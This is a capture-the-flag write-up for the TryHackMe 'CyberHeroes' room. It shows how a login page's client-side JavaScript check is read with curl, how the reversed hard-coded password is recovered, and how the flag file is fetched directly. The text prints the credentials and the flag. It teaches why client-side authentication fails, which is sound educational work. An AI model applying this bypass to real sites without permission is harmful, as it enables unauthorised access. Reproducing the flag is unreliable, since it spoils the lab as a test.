# TryHackMe - CyberHeroes (Web Security)

- **Room:** [CyberHeroes](https://tryhackme.com)
- **Category:** Web Security (Client-Side Authentication Bypass)
- **Difficulty:** Easy

---

## 📋 Scenario
The goal of this challenge is to bypass the authentication mechanism on the **CyberHeroes** login page (`login.html`) and retrieve the hidden flag.

---

## 🔍 Step-by-Step Walkthrough

### 1. Reconnaissance & Source Code Inspection
By inspecting the homepage (`index.html`), we discover a link to `login.html`. Using `curl` and `grep` from a Linux terminal, we inspect the client-side authentication script inside `login.html`:

```bash
curl -s http://<TARGET_IP>/login.html | grep -A 18 "function authenticate"
```

**Vulnerable JavaScript Code:**
```javascript
function authenticate() {
  a = document.getElementById('uname')
  b = document.getElementById('pass')
  const RevereString = str => [...str].reverse().join('');
  if (a.value=="h3ck3rBoi" & b.value==RevereString("54321@terceSrepuS")) {
    var xhttp = new XMLHttpRequest();
    xhttp.onreadystatechange = function() {
      if (this.readyState == 4 && this.status == 200) {
        document.getElementById("flag").innerHTML = this.responseText ;
        document.getElementById("todel").innerHTML = "";
        document.getElementById("rm").remove() ;
      }
    };
    xhttp.open("GET", "RandomLo0o0o0o0o0o0o0o0o0o0gpath12345_Flag_"+a.value+"_"+b.value+".txt", true);
    xhttp.send();
  }
  else {
    alert("Incorrect Password, try again.. you got this hacker !")
  }
}
```

### 2. Analyzing the Vulnerability
Authentication is handled entirely **client-side** in JavaScript:
* **Username (`a.value`):** `h3ck3rBoi`
* **Password (`b.value`):** The reverse of `"54321@terceSrepuS"`, which gives **`SuperSecret@12345`** (verified with `echo "54321@terceSrepuS" | rev`).
* **Flag Location:** Once authenticated, the script sends a `GET` request to a dynamically constructed `.txt` file containing both credentials in its filename.

### 3. Retrieving the Flag
We reconstruct the exact target path in Bash and fetch the flag directly via `curl`:

```bash
USER="h3ck3rBoi"
PASS="SuperSecret@12345"
PATH_FILE="RandomLo0o0o0o0o0o0o0o0o0o0gpath12345_Flag_${USER}_${PASS}.txt"
curl -i "http://<TARGET_IP>/${PATH_FILE}"
```

**Flag:**
```text
flag{edb0be532c540b1a150c3a7e85d2466e}
```

---

## 💡 Key Takeaways
- **Never rely on client-side authentication:** Any credential check written in front-end JavaScript is visible to anyone inspecting the page source.
- **Security by obscurity fails:** Reversing a password string (`RevereString`) or hiding a file behind a long random path does not protect sensitive data once the source code is exposed.
